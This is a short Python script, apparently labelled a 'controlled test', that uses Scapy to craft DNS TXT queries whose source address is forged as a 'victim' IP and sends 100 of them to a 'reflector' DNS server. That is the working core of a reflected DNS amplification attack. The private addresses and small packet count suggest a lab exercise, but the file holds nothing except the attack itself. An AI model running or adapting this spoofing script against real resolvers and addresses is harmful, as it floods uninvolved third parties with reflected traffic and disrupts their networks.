from scapy.all import IP, UDP, DNS, DNSQR, send

REFLECTOR_IP = "10.0.1.1"
VICTIM_IP = "10.0.2.2"

packet = (
    IP(src=VICTIM_IP, dst=REFLECTOR_IP) /
    UDP(sport=40000, dport=53) /
    DNS(
        rd=1,
        qd=DNSQR(
            qname="amplify.test",
            qtype="TXT"
        )
    )
)

print("Starting controlled DNS amplification test")
print("Sending 100 DNS queries at 10 ms intervals")

send(packet, count=100, inter=0.01, verbose=False)

print("Attack traffic generation completed")
